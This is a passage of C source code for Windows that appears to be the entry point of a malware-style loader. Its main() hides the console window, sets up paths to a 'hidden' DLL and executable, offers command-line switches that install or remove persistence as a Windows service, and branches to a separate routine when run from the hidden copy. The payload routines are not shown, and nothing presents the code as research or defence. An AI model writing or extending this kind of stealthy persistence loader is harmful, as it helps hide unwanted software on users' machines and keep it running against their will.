    fs_service_report(&state, SERVICE_STOPPED, 0U);
    if (state.stop_event != NULL) {
        CloseHandle(state.stop_event);
        state.stop_event = NULL;
    }
}
#endif /* BUILD_DLL */

#ifndef BUILD_DLL
int main(int argc, char **argv) {
    fs_hide_console();

    fs_loader_paths_s paths = {0};
    if (!fs_loader_paths_build(&paths)) {
        return 1;
    }

    if (argc > 1 &&
        (strcmp(argv[1], "--svc-persist") == 0 || strcmp(argv[1], "--svc-unpersist") == 0)) {
        const char *dll_path =
            (argc > 2 && argv[2] != NULL && argv[2][0] != '\0') ? argv[2] : paths.hidden_dll;
        return fs_service_helper_run(argv[1], &paths, dll_path);
    }

    if (_stricmp(paths.current_exe, paths.hidden_exe) == 0) {
        return fs_hidden_run(&paths);
    }

    return fs_loader_run(&paths);
}
#endif /* !BUILD_DLL */
